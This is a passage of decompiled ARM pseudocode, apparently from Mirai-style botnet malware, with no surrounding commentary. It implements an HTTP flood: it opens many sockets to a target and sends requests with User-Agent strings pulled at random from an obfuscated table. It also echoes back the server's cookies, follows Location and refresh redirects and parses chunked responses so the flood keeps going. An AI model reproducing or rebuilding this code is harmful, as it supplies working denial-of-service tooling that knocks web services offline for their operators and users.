          *(undefined1 *)(iVar10 + -0x10) = 0;
          *(undefined4 *)(iVar10 + -0x14) = 0xffffffff;
          __aeabi_idivmod(iVar30,param_1);
          pvVar28 = (void *)(iVar10 + 0x200);
          iVar27 = extraout_r1 * 0x18 + param_2;
          *(undefined4 *)(iVar10 + -4) = *(undefined4 *)(iVar27 + 0x10);
          util_strcpy(pvVar28,iVar7);
          if (*(char *)(iVar10 + 0x200) != '/') {
            sVar12 = util_strlen(pvVar28);
            memmove((void *)(iVar10 + 0x201),pvVar28,sVar12);
            *(undefined1 *)(iVar10 + 0x200) = 0x2f;
          }
          util_strcpy(iVar10 + 0x58c,iVar5);
          util_strcpy(iVar10 + 0x583,iVar5);
          util_strcpy(iVar10 + 0x301,iVar6);
          if (*(byte *)(iVar27 + 0x14) < 0x20) {
            uVar23 = *(uint *)(iVar27 + 0x10);
            uVar13 = rand_next();
            uVar13 = (uVar23 << 0x18 | (uVar23 >> 8 & 0xff) << 0x10 | (uVar23 >> 0x10 & 0xff) << 8 |
                     uVar23 >> 0x18) + (uVar13 >> (uint)*(byte *)(iVar27 + 0x14));
            *(uint *)(iVar10 + -4) =
                 uVar13 * 0x1000000 | (uVar13 >> 8 & 0xff) << 0x10 | (uVar13 >> 0x10 & 0xff) << 8 |
                 uVar13 >> 0x18;
          }
          uVar13 = rand_next();
          switch(uVar13 - (((uint)((ulonglong)uVar13 * 0xcccccccd >> 0x20) & 0xfffffffc) +
                          uVar13 / 5)) {
          case 1:
            table_unlock_val(0x30);
            uVar19 = table_retrieve_val(0x30,0);
            util_strcpy(iVar10,uVar19);
            table_lock_val(0x30);
            break;
          case 2:
            table_unlock_val(0x31);
            uVar19 = table_retrieve_val(0x31,0);
            util_strcpy(iVar10,uVar19);
            table_lock_val(0x31);
            break;
          case 3:
            table_unlock_val(0x32);
            uVar19 = table_retrieve_val(0x32,0);
            util_strcpy(iVar10,uVar19);
            table_lock_val(0x32);
            break;
          case 4:
            table_unlock_val(0x33);
            uVar19 = table_retrieve_val(0x33,0);
            util_strcpy(iVar10,uVar19);
            table_lock_val(0x33);
            break;
          default:
            table_unlock_val(0x2f);
            uVar19 = table_retrieve_val(0x2f,0);
            util_strcpy(iVar10,uVar19);
            table_lock_val(0x2f);
          }
          util_strcpy(pvVar28,iVar7);
          iVar30 = iVar30 + 1;
          iVar10 = iVar10 + 0xc44;
        } while (iVar30 < (int)__nmemb);
      }
LAB_00012014:
      do {
        do {
          do {
            tVar14 = time((time_t *)0x0);
            memset(&fStack_5130,0,0x80);
            memset(&fStack_50b0,0,0x80);
          } while ((int)sVar8 < 1);
          iVar7 = 0;
          iVar6 = 0;
          iVar5 = (int)pvVar11 + 0x597;
          do {
            cVar1 = *(char *)(iVar5 + -0x593);
            if (cVar1 == '\x01') {
              if (*(int *)(iVar5 + 0x19) != 0) {
                *(undefined1 *)(iVar5 + -0x593) = 4;
switchD_000120a8_caseD_4:
                *(undefined4 *)(iVar5 + 0x21) = 0xffffffff;
                *(undefined4 *)(iVar5 + 0x15) = 0;
                util_zero(iVar5 + 0x2ad,0x400);
                *(undefined4 *)(iVar5 + 0x2a9) = 0;
                util_zero(auStack_5030,0x2800);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,iVar5);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,&DAT_0007d178);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,iVar5 + -899);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10," HTTP/1.1\r\nUser-Agent: ");
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,iVar5 + -0x583);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,"\r\nHost: ");
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,iVar5 + -0x282);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                table_unlock_val(0x20);
                iVar10 = util_strlen(auStack_5030);
                uVar19 = table_retrieve_val(0x20,0);
                util_strcpy(auStack_5030 + iVar10,uVar19);
                table_lock_val(0x20);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                table_unlock_val(0x21);
                iVar10 = util_strlen(auStack_5030);
                uVar19 = table_retrieve_val(0x21,0);
                util_strcpy(auStack_5030 + iVar10,uVar19);
                table_lock_val(0x21);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                table_unlock_val(0x22);
                iVar10 = util_strlen(auStack_5030);
                uVar19 = table_retrieve_val(0x22,0);
                util_strcpy(auStack_5030 + iVar10,uVar19);
                table_lock_val(0x22);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                if (iVar4 == 0) {
                  if (0 < *(int *)(iVar5 + 0x25)) goto LAB_00012860;
                  iVar10 = util_strlen(auStack_5030);
                  util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                }
                else {
                  table_unlock_val(0x23);
                  iVar10 = util_strlen(auStack_5030);
                  uVar19 = table_retrieve_val(0x23,0);
                  util_strcpy(auStack_5030 + iVar10,uVar19);
                  table_lock_val(0x23);
                  iVar10 = util_strlen(auStack_5030);
                  util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                  iVar10 = util_strlen(auStack_5030);
                  uVar19 = table_retrieve_val(0x28,0);
                  util_strcpy(auStack_5030 + iVar10,uVar19);
                  iVar10 = util_strlen(auStack_5030);
                  util_strcpy(auStack_5030 + iVar10,&DAT_0007d178);
                  uVar19 = util_strlen(iVar4);
                  iVar10 = util_strlen(auStack_5030);
                  util_itoa(uVar19,10,auStack_5030 + iVar10);
                  iVar10 = util_strlen(auStack_5030);
                  util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                  if (*(int *)(iVar5 + 0x25) < 1) {
                    iVar10 = util_strlen(auStack_5030);
                    util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                  }
                  else {
LAB_00012860:
                    iVar10 = util_strlen(auStack_5030);
                    util_strcpy(auStack_5030 + iVar10,"Cookie: ");
                    local_5154 = (byte *)0x0;
                    if (0 < *(int *)(iVar5 + 0x25)) {
                      do {
                        iVar10 = util_strlen(auStack_5030);
                        util_strcpy(auStack_5030 + iVar10,iVar5 + (int)local_5154 * 0x80 + 0x29);
                        iVar10 = util_strlen(auStack_5030);
                        util_strcpy(auStack_5030 + iVar10,&DAT_0007d1b0);
                        local_5154 = local_5154 + 1;
                      } while ((int)local_5154 < *(int *)(iVar5 + 0x25));
                    }
                    iVar10 = util_strlen(auStack_5030);
                    util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                    iVar10 = util_strlen(auStack_5030);
                    util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                    if (iVar4 == 0) goto LAB_00012590;
                  }
                  iVar10 = util_strlen(auStack_5030);
                  util_strcpy(auStack_5030 + iVar10,iVar4);
                }
LAB_00012590:
                iVar10 = util_strcmp(iVar5,iVar5 + 9);
                if (iVar10 == 0) {
                  util_strcpy(iVar5,iVar5 + 9);
                }
                iVar10 = *(int *)(iVar5 + -0x597);
                sVar12 = util_strlen(auStack_5030);
                send(iVar10,auStack_5030,sVar12,0x4000);
                *(time_t *)(iVar5 + -0x58b) = tVar14;
                *(undefined1 *)(iVar5 + -0x593) = 6;
                iVar10 = __fdelt_chk(*(undefined4 *)(iVar5 + -0x597));
                uVar13 = *(uint *)(iVar5 + -0x597);
                if (iVar7 < (int)uVar13) {
                  iVar7 = uVar13 + 1;
                }
                fStack_5130.fds_bits[iVar10] = fStack_5130.fds_bits[iVar10] | 1 << (uVar13 & 0x1f);
                goto LAB_0001210c;
              }
              *(undefined1 *)(iVar5 + -0x593) = 0;
LAB_000126d8:
              local_5140.sa_family = 0;
              local_5140.sa_data[0] = '\0';
              local_5140.sa_data[1] = '\0';
              local_5140.sa_data[2] = '\0';
              local_5140.sa_data[3] = '\0';
              local_5140.sa_data[4] = '\0';
              local_5140.sa_data[5] = '\0';
              local_5140.sa_data[6] = '\0';
              local_5140.sa_data[7] = '\0';
              local_5140.sa_data[8] = '\0';
              local_5140.sa_data[9] = '\0';
              local_5140.sa_data[10] = '\0';
              local_5140.sa_data[0xb] = '\0';
              local_5140.sa_data[0xc] = '\0';
              local_5140.sa_data[0xd] = '\0';
              if (*(int *)(iVar5 + -0x597) != -1) {
                close(*(int *)(iVar5 + -0x597));
              }
              iVar10 = socket(2,1,0);
              *(int *)(iVar5 + -0x597) = iVar10;
              if (iVar10 != -1) {
                uVar13 = fcntl(iVar10,3,0);
                fcntl(iVar10,4,uVar13 | 0x800);
                local_5154 = (byte *)0xffff;
                setsockopt(*(int *)(iVar5 + -0x597),0,8,&local_5154,4);
                *(time_t *)(iVar5 + -0x58f) = tVar14;
                local_5140.sa_data._2_4_ = *(undefined4 *)(iVar5 + -0x587);
                *(undefined1 *)(iVar5 + -0x593) = 2;
                local_5140.sa_data._0_2_ =
                     (ushort)((uVar9 & 0xff) << 8) | (ushort)(uVar9 >> 8) & 0xff;
                local_5140.sa_family = 2;
                connect(*(int *)(iVar5 + -0x597),&local_5140,0x10);
                iVar10 = __fdelt_chk(*(undefined4 *)(iVar5 + -0x597));
                uVar13 = *(uint *)(iVar5 + -0x597);
                fStack_50b0.fds_bits[iVar10] = fStack_50b0.fds_bits[iVar10] | 1 << (uVar13 & 0x1f);
                if (iVar7 < (int)uVar13) goto LAB_00012108;
              }
            }
            else {
              if (cVar1 == '\0') goto LAB_000126d8;
              switch(cVar1) {
              case '\x02':
                if ((uint)(tVar14 - *(int *)(iVar5 + -0x58f)) < 0x1f) {
                  iVar10 = __fdelt_chk();
                  uVar13 = *(uint *)(iVar5 + -0x597);
                  if (iVar7 < (int)uVar13) {
                    iVar7 = uVar13 + 1;
                  }
                  fStack_50b0.fds_bits[iVar10] = fStack_50b0.fds_bits[iVar10] | 1 << (uVar13 & 0x1f)
                  ;
                }
                else {
                  *(undefined1 *)(iVar5 + -0x593) = 0;
                  close(*(int *)(iVar5 + -0x597));
                  *(undefined4 *)(iVar5 + -0x597) = 0xffffffff;
                }
                break;
              default:
                *(undefined1 *)(iVar5 + -0x593) = 0;
                close(*(int *)(iVar5 + -0x597));
                *(undefined4 *)(iVar5 + -0x597) = 0xffffffff;
                break;
              case '\x04':
                goto switchD_000120a8_caseD_4;
              case '\x06':
              case '\a':
              case '\n':
                iVar10 = __fdelt_chk(*(undefined4 *)(iVar5 + -0x597));
                uVar13 = *(uint *)(iVar5 + -0x597);
                fStack_5130.fds_bits[iVar10] = fStack_5130.fds_bits[iVar10] | 1 << (uVar13 & 0x1f);
                if ((int)uVar13 <= iVar7) break;
LAB_00012108:
                iVar7 = uVar13 + 1;
              }
            }
LAB_0001210c:
            iVar6 = iVar6 + 1;
            iVar5 = iVar5 + 0xc44;
          } while (iVar6 < (int)__nmemb);
        } while (iVar7 == 0);
        local_5148.tv_sec = 1;
        local_5148.tv_usec = 0;
        iVar5 = select(iVar7,&fStack_5130,&fStack_50b0,(fd_set *)0x0,&local_5148);
        tVar14 = time((time_t *)0x0);
      } while (iVar5 < 1);
      iVar6 = 0;
      iVar5 = (int)pvVar11 + 0x215;
LAB_000121e0:
      iVar7 = iVar5 + -0x215;
      if (*(int *)(iVar5 + -0x215) != -1) {
        iVar10 = __fdelt_chk();
        uVar13 = *(uint *)(iVar5 + -0x215);
        if ((fStack_50b0.fds_bits[iVar10] & 1 << (uVar13 & 0x1f)) == 0) {
LAB_00012188:
          iVar10 = __fdelt_chk(uVar13);
          uVar13 = *(uint *)(iVar5 + -0x215);
          if ((fStack_5130.fds_bits[iVar10] & 1 << (uVar13 & 0x1f)) != 0) {
            cVar1 = *(char *)(iVar5 + -0x211);
            if (cVar1 == '\x06') {
              util_zero(&local_2830,0x2800);
              sVar16 = recv(*(int *)(iVar5 + -0x215),&local_2830,0x2800,0x4002);
              if (sVar16 < 1) goto LAB_00012848;
              iVar10 = util_memsearch(&local_2830,sVar16,&DAT_0007d1b4,4);
              bVar2 = iVar10 == -1 && sVar16 < 0x2800;
              if (iVar10 != -1 || sVar16 >= 0x2800) {
                iVar10 = util_memsearch(&local_2830,sVar16,&DAT_0007d1b4,4);
                abStack_282c[iVar10 + -4] = 0;
                uVar19 = table_retrieve_val(0x2e,0);
                iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                if (iVar10 != -1) {
                  *(undefined4 *)(iVar5 + 0x397) = 2;
                }
                uVar19 = table_retrieve_val(0x2d,0);
                iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                *(undefined4 *)(iVar5 + 0x39b) = 0;
                if (iVar10 != -1) {
                  *(undefined4 *)(iVar5 + 0x397) = 1;
                }
                uVar19 = table_retrieve_val(0x2c,0);
                iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                if (iVar10 != -1) {
                  uVar19 = table_retrieve_val(0x2c,0);
                  iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                  if (abStack_282c[iVar10 + -4] == 0x20) {
                    iVar10 = iVar10 + 1;
                  }
                  pbVar25 = abStack_282c + iVar10 + -4;
                  iVar30 = util_memsearch(pbVar25,sVar16 - iVar10,&DAT_0007d1a0,2);
                  if (iVar30 != -1) {
                    if (1 < iVar30) {
                      iVar30 = iVar30 + -2;
                    }
                    abStack_282c[iVar30 + iVar10 + -4] = 0;
                    uVar19 = util_strlen(pbVar25);
                    uVar29 = table_retrieve_val(0x2b,0);
                    iVar10 = util_stristr(pbVar25,uVar19,uVar29);
                    if (iVar10 != 0) {
                      *(undefined4 *)(iVar5 + 0x39b) = 1;
                    }
                  }
                }
                *(undefined4 *)(iVar5 + 0x39f) = 0;
                uVar19 = table_retrieve_val(0x29,0);
                iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                if (iVar10 != -1) {
                  uVar19 = table_retrieve_val(0x29,0);
                  iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                  if (abStack_282c[iVar10 + -4] == 0x20) {
                    iVar10 = iVar10 + 1;
                  }
                  pbVar25 = abStack_282c + iVar10 + -4;
                  iVar30 = util_memsearch(pbVar25,sVar16 - iVar10,&DAT_0007d1a0,2);
                  if (iVar30 != -1) {
                    if (1 < iVar30) {
                      iVar30 = iVar30 + -2;
                    }
                    abStack_282c[iVar30 + iVar10 + -4] = 0;
                    uVar19 = util_strlen(pbVar25);
                    uVar29 = table_retrieve_val(0x2a,0);
                    iVar10 = util_stristr(pbVar25,uVar19,uVar29);
                    if (iVar10 != 0) {
                      *(undefined4 *)(iVar5 + 0x39f) = 1;
                    }
                  }
                }
                uVar19 = table_retrieve_val(0x28,0);
                iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                if (iVar10 == -1) {
                  *(undefined4 *)(iVar5 + 0x3a3) = 0;
                }
                else {
                  uVar19 = table_retrieve_val(0x28,0);
                  iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                  if (abStack_282c[iVar10 + -4] == 0x20) {
                    iVar10 = iVar10 + 1;
                  }
                  iVar30 = util_memsearch(abStack_282c + iVar10 + -4,sVar16 - iVar10,&DAT_0007d1a0,2
                                         );
                  if (iVar30 != -1) {
                    if (1 < iVar30) {
                      iVar30 = iVar30 + -2;
                    }
                    abStack_282c[iVar30 + iVar10 + -4] = 0;
                    uVar19 = util_atoi(abStack_282c + iVar10 + -4,10);
                    *(undefined4 *)(iVar5 + 0x3a3) = uVar19;
                  }
                }
                iVar10 = 0;
LAB_00012cd0:
                do {
                  uVar19 = table_retrieve_val(0x27,0);
                  iVar30 = util_stristr(abStack_282c + iVar10 + -4,sVar16,uVar19);
                  if ((iVar30 == -1) || (4 < *(int *)(iVar5 + 0x3a7))) goto LAB_000130c8;
                  uVar19 = table_retrieve_val(0x27,0);
                  iVar30 = util_stristr(abStack_282c + iVar10 + -4,sVar16,uVar19);
                  iVar18 = sVar16 - iVar10;
                  iVar27 = iVar10 + iVar30;
                  if (abStack_282c[iVar10 + iVar30 + -4] == 0x20) {
                    iVar30 = iVar30 + 1;
                    iVar27 = iVar10 + iVar30;
                  }
                  iVar10 = iVar27;
                  iVar18 = iVar18 - iVar30;
                  pbVar25 = abStack_282c + iVar10 + -4;
                  iVar30 = util_memsearch(pbVar25,iVar18,&DAT_0007d1a0,2);
                  if (iVar30 != -1) {
                    if (1 < iVar30) {
                      iVar30 = iVar30 + -2;
                    }
                    iVar27 = util_memsearch(pbVar25,iVar18,&DAT_0007d1bc,1);
                    if (0 < iVar27) {
                      iVar30 = util_memsearch(pbVar25,iVar18,&DAT_0007d1bc,1);
                      iVar30 = iVar30 + -1;
                    }
                    local_5154 = (byte *)0x0;
                    abStack_282c[iVar30 + iVar10 + -4] = 0;
                    while( true ) {
                      iVar30 = util_strlen(pbVar25);
                      pbVar26 = local_5154;
                      if (iVar30 <= (int)local_5154) break;
                      if (local_5154[(int)pbVar25] == 0x3d) goto LAB_00012e04;
                      local_5154 = local_5154 + 1;
                    }
                    if (local_5154[(int)pbVar25] == 0x3d) {
LAB_00012e04:
                      local_5154 = (byte *)0x0;
                      if (0 < *(int *)(iVar5 + 0x3a7)) {
                        do {
                          iVar30 = util_strncmp(pbVar25,iVar7 + (int)local_5154 * 0x80 + 0x5c0,
                                                pbVar26);
                          if (iVar30 != 0) goto LAB_00012cd0;
                          local_5154 = local_5154 + 1;
                        } while ((int)local_5154 < *(int *)(iVar5 + 0x3a7));
                      }
                      iVar30 = util_strlen(pbVar25);
                      if (iVar30 < 0x80) {
                        util_strcpy(iVar7 + *(int *)(iVar5 + 0x3a7) * 0x80 + 0x5c0,pbVar25);
                        *(int *)(iVar5 + 0x3a7) = *(int *)(iVar5 + 0x3a7) + 1;
                      }
                    }
                  }
                } while( true );
              }
            }
            else if (cVar1 == '\a') {
              piVar15 = __errno_location();
              pvVar28 = (void *)(iVar5 + 0x62f);
              while( true ) {
                iVar10 = *(int *)(iVar5 + 0x62b);
                if (iVar10 == 0x400) {
                  memmove(pvVar28,(void *)(iVar5 + 0x66f),0x3c0);
                  iVar10 = 0x3c0;
                  sVar12 = 0x40;
                  *(undefined4 *)(iVar5 + 0x62b) = 0x3c0;
                }
                else {
                  sVar12 = 0x400 - iVar10;
                }
                iVar30 = *(int *)(iVar5 + -0x215);
                *piVar15 = 0;
                sVar16 = recv(iVar30,(void *)((int)pvVar28 + iVar10),sVar12,0x4000);
                if (sVar16 == 0) {
                  *piVar15 = 0x68;
                  goto LAB_00012848;
                }
                if (sVar16 == -1) break;
                *(time_t *)(iVar5 + -0x20d) = tVar14;
                *(int *)(iVar5 + 0x62b) = *(int *)(iVar5 + 0x62b) + sVar16;
                do {
                  sVar12 = *(size_t *)(iVar5 + 0x3a3);
                  while( true ) {
                    if ((int)sVar12 < 1) {
                      sVar17 = sVar12;
                      if (sVar12 != 0) goto LAB_00012fb8;
                    }
                    else {
                      sVar22 = *(size_t *)(iVar5 + 0x62b);
                      sVar17 = sVar22;
                      if ((int)sVar12 <= (int)sVar22) {
                        sVar17 = sVar12;
                      }
                      iVar10 = sVar12 - sVar17;
                      *(int *)(iVar5 + 0x3a3) = iVar10;
                      if (*(int *)(iVar5 + 0x397) == 1) {
                        uVar19 = table_retrieve_val(0x24,0);
                        iVar10 = util_memsearch(pvVar28,sVar22,uVar19,0xb);
                        if (iVar10 != -1) {
                          uVar29 = *(undefined4 *)(iVar5 + 0x62b);
                          uVar19 = table_retrieve_val(0x24,0);
                          iVar10 = util_memsearch(pvVar28,uVar29,uVar19,0xb);
                          iVar27 = iVar7 + iVar10 + 0x844;
                          iVar30 = util_memsearch(iVar27,*(int *)(iVar5 + 0x62b) - iVar10,"\'",1);
                          *(undefined1 *)(iVar7 + iVar10 + iVar30 + 0x843) = 0;
                          if ((*(int *)(iVar5 + 0x3a7) < 5) &&
                             (iVar18 = util_strlen(iVar27), iVar18 < 0x80)) {
                            util_strcpy(iVar7 + *(int *)(iVar5 + 0x3a7) * 0x80 + 0x5c0,iVar27);
                            iVar18 = iVar7 + *(int *)(iVar5 + 0x3a7) * 0x80 + 0x5c0;
                            iVar27 = util_strlen(iVar18);
                            iVar10 = iVar30 + 3 + iVar10;
                            util_strcpy(iVar18 + iVar27,"=");
                            iVar27 = iVar7 + iVar10 + 0x844;
                            iVar30 = util_memsearch(iVar27,*(int *)(iVar5 + 0x62b) - iVar10,"\'",1);
                            *(undefined1 *)(iVar7 + iVar10 + iVar30 + 0x843) = 0;
                            iVar10 = iVar7 + *(int *)(iVar5 + 0x3a7) * 0x80 + 0x5c0;
                            iVar7 = util_strlen(iVar10);
                            util_strcpy(iVar10 + iVar7,iVar27);
                            *(int *)(iVar5 + 0x3a7) = *(int *)(iVar5 + 0x3a7) + 1;
                          }
                          *(undefined4 *)(iVar5 + 0x3a3) = 0xffffffff;
                          *(undefined1 *)(iVar5 + -0x211) = 10;
                          goto LAB_000121c8;
                        }
                        iVar10 = *(int *)(iVar5 + 0x3a3);
                      }
                      if (iVar10 != 0) goto LAB_00012f28;
                    }
                    if (*(int *)(iVar5 + 0x39f) == 1) break;
                    sVar12 = *(int *)(iVar5 + 0x62b) - sVar17;
                    *(size_t *)(iVar5 + 0x3a3) = sVar12;
                    if (sVar12 == 0) goto LAB_000130b8;
                    if (sVar17 == 0) goto LAB_00012fb8;
                    *(size_t *)(iVar5 + 0x62b) = sVar12;
                    memmove(pvVar28,(void *)((int)pvVar28 + sVar17),sVar12);
                    *(undefined1 *)(iVar7 + sVar12 + 0x844) = 0;
                  }
                  iVar10 = util_memsearch(pvVar28,*(int *)(iVar5 + 0x62b),&DAT_0007d1a0,2);
                  if (iVar10 != -1) {
                    sVar17 = util_memsearch(pvVar28,*(undefined4 *)(iVar5 + 0x62b),&DAT_0007d1a0,2);
                    *(undefined1 *)(iVar7 + sVar17 + 0x842) = 0;
                    iVar10 = util_memsearch(pvVar28,sVar17,&DAT_0007d1bc,1);
                    if (iVar10 != -1) {
                      iVar10 = util_memsearch(pvVar28,sVar17,&DAT_0007d1bc,1);
                      *(undefined1 *)(iVar7 + iVar10 + 0x844) = 0;
                    }
                    iVar10 = util_atoi(pvVar28,0x10);
                    if (iVar10 == 0) {
LAB_000130b8:
                      *(undefined1 *)(iVar5 + -0x211) = 1;
                      goto LAB_000121c8;
                    }
                    *(int *)(iVar5 + 0x3a3) = iVar10 + 2;
                  }
LAB_00012f28:
                  if (sVar17 == 0) break;
                  sVar12 = *(int *)(iVar5 + 0x62b) - sVar17;
                  *(size_t *)(iVar5 + 0x62b) = sVar12;
                  memmove(pvVar28,(void *)((int)pvVar28 + sVar17),sVar12);
                  *(undefined1 *)(iVar7 + sVar12 + 0x844) = 0;
                } while (sVar12 != 0);
LAB_00012fb8:
                if (*(char *)(iVar5 + -0x211) != '\a') goto LAB_000121c8;
              }
              if (*piVar15 != 0xb) goto LAB_00012848;
            }
            else if (cVar1 == '\n') {
              piVar15 = __errno_location();
              while( true ) {
                *piVar15 = 0;
                sVar16 = recv(uVar13,&local_2830,0x2800,0x4000);
                if (sVar16 == 0) break;
                if (sVar16 == -1) {
                  if (*piVar15 != 0xb) goto LAB_00012848;
                  if (*(char *)(iVar5 + -0x211) != '\0') goto LAB_000131a8;
                  goto LAB_000121c8;
                }
                uVar13 = *(uint *)(iVar5 + -0x215);
              }
              *piVar15 = 0x68;
              goto LAB_00012848;
            }
          }
        }
        else {
          local_5150[0] = 0;
          local_5150[1] = 4;
          iVar10 = getsockopt(uVar13,1,4,local_5150,(socklen_t *)(local_5150 + 1));
          if (iVar10 == 0 && local_5150[0] == 0) {
            uVar13 = *(uint *)(iVar5 + -0x215);
            *(undefined1 *)(iVar5 + -0x211) = 4;
            goto LAB_00012188;
          }
LAB_00012848:
          close(*(int *)(iVar5 + -0x215));
          *(undefined1 *)(iVar5 + -0x211) = 0;
          *(undefined4 *)(iVar5 + -0x215) = 0xffffffff;
        }
      }
      goto LAB_000121c8;
    }
  }
  if (local_2c != *DAT_00012938) {
    __stack_chk_fail();
  }
  return;
LAB_000130c8:
  uVar19 = table_retrieve_val(0x26,0);
  iVar7 = util_stristr(&local_2830,sVar16,uVar19);
  if (iVar7 != -1) {
    uVar19 = table_retrieve_val(0x26,0);
    iVar7 = util_stristr(&local_2830,sVar16,uVar19);
    if (abStack_282c[iVar7 + -4] == 0x20) {
      iVar7 = iVar7 + 1;
    }
    pbVar25 = abStack_282c + iVar7 + -4;
    iVar10 = util_memsearch(pbVar25,sVar16 - iVar7,&DAT_0007d1a0,2);
    if (iVar10 != -1) {
      if (1 < iVar10) {
        iVar10 = iVar10 + -2;
      }
      abStack_282c[iVar10 + iVar7 + -4] = 0;
      iVar30 = util_memsearch(pbVar25,iVar10 + 1,&DAT_0007d1c0,4);
      if (iVar30 == 4) {
        if (abStack_282c[iVar7] == 0x73) {
          iVar30 = 8;
        }
        else {
          iVar30 = 7;
        }
        memmove(pbVar25,pbVar25 + iVar30,(iVar10 + 1) - iVar30);
        local_5154 = (byte *)0x0;
        bVar20 = abStack_282c[iVar7 + -4];
        pbVar26 = local_5154;
        if (bVar20 != 0) {
          pbVar24 = pbVar25;
          do {
            if (bVar20 == 0x2f) {
              *pbVar24 = 0;
              pbVar26 = local_5154;
              if (bVar2) {
                local_5154 = local_5164;
                pbVar26 = local_5154;
              }
              break;
            }
            local_5164 = pbVar24 + (1 - (int)pbVar25);
            pbVar24 = pbVar24 + 1;
            bVar20 = *pbVar24;
            bVar2 = true;
            pbVar26 = local_5164;
          } while (bVar20 != 0);
        }
        local_5154 = pbVar26;
        iVar7 = util_strlen(pbVar25);
        if ((0 < iVar7) && (iVar7 = util_strlen(pbVar25), iVar7 < 0x80)) {
          util_strcpy(iVar5 + 0x100,pbVar25);
        }
        iVar7 = util_strlen(pbVar25 + (int)(local_5154 + 1));
        if (iVar7 < 0x100) {
          util_zero(iVar5,0xff);
          iVar7 = util_strlen(pbVar25 + (int)(local_5154 + 1));
          if (0 < iVar7) goto LAB_00013638;
        }
      }
      else if (abStack_282c[iVar7 + -4] == 0x2f) {
        util_zero(iVar5,0xff);
        iVar7 = util_strlen(pbVar25 + (int)(local_5154 + 1));
        if ((0 < iVar7) && (iVar7 = util_strlen(pbVar25 + (int)(local_5154 + 1)), iVar7 < 0x100)) {
LAB_00013638:
          util_strcpy(iVar5,pbVar25 + (int)(local_5154 + 1));
        }
      }
LAB_000131a8:
      *(undefined1 *)(iVar5 + -0x211) = 1;
      goto LAB_000121c8;
    }
  }
  uVar19 = table_retrieve_val(0x25,0);
  iVar7 = util_stristr(&local_2830,sVar16,uVar19);
  if (iVar7 != -1) {
    uVar19 = table_retrieve_val(0x25,0);
    iVar7 = util_stristr(&local_2830,sVar16,uVar19);
    if (abStack_282c[iVar7 + -4] == 0x20) {
      iVar7 = iVar7 + 1;
    }
    pbVar25 = abStack_282c + iVar7 + -4;
    iVar10 = util_memsearch(pbVar25,sVar16 - iVar7,&DAT_0007d1a0,2);
    if (iVar10 != -1) {
      if (1 < iVar10) {
        iVar10 = iVar10 + -2;
      }
      local_5154 = (byte *)0x0;
      abStack_282c[iVar10 + iVar7 + -4] = 0;
      uVar13 = (uint)abStack_282c[iVar7 + -4];
      pbVar26 = pbVar25;
      if (uVar13 - 0x30 < 10) {
        pbVar24 = abStack_282c + iVar7 + -3;
        pbVar3 = (byte *)0x1;
        do {
          local_5154 = pbVar3;
          pbVar26 = pbVar24;
          uVar13 = (uint)*pbVar26;
          pbVar24 = pbVar26 + 1;
          pbVar3 = local_5154 + 1;
        } while (uVar13 - 0x30 < 10);
      }
      if (uVar13 != 0) {
        pbVar24 = local_5154 + 1;
        *pbVar26 = 0;
        if (pbVar25[(int)pbVar24] == 0x20) {
          pbVar24 = local_5154 + 2;
        }
        local_5154 = pbVar24;
        uVar19 = util_strlen(pbVar25 + (int)pbVar24);
        iVar7 = util_stristr(pbVar25 + (int)pbVar24,uVar19,&DAT_0007d1c8);
        if (iVar7 != -1) {
          pbVar26 = pbVar25 + (int)local_5154;
          uVar19 = util_strlen(pbVar26);
          iVar7 = util_stristr(pbVar26,uVar19,&DAT_0007d1c8);
          local_5154 = local_5154 + iVar7;
        }
        if (pbVar25[(int)local_5154] == 0x22) {
          local_5154 = local_5154 + 1;
          iVar7 = util_strlen(pbVar25 + (int)local_5154);
          if ((pbVar25 + iVar7 + (int)local_5154)[-1] == 0x22) {
            iVar7 = util_strlen(pbVar25 + (int)local_5154);
            (pbVar25 + iVar7 + (int)local_5154)[-1] = 0;
          }
        }
        iVar7 = util_atoi(pbVar25,10);
        if (iVar7 - 1U < 9) {
          while (uVar13 = time((time_t *)0x0), uVar13 < (uint)(tVar14 + iVar7)) {
            sleep(1);
          }
        }
        pbVar26 = local_5154;
        pbVar24 = pbVar25 + (int)local_5154;
        uVar19 = util_strlen(pbVar24);
        iVar7 = util_stristr(pbVar24,uVar19,&DAT_0007d1c0);
        if (iVar7 == 4) {
          local_5154 = (byte *)0x7;
          if (pbVar24[4] == 0x73) {
            local_5154 = (byte *)0x8;
          }
          memmove(pbVar24,pbVar24 + (int)local_5154,(iVar10 + 1) - (int)local_5154);
          bVar20 = pbVar25[(int)pbVar26];
          local_5154 = (byte *)0x0;
          pbVar25 = local_5154;
          if (bVar20 != 0) {
            pbVar26 = pbVar24;
            do {
              if (bVar20 == 0x2f) {
                *pbVar26 = 0;
                pbVar25 = local_5154;
                if (bVar2) {
                  local_5154 = local_5160;
                  pbVar25 = local_5154;
                }
                break;
              }
              local_5160 = pbVar26 + (1 - (int)pbVar24);
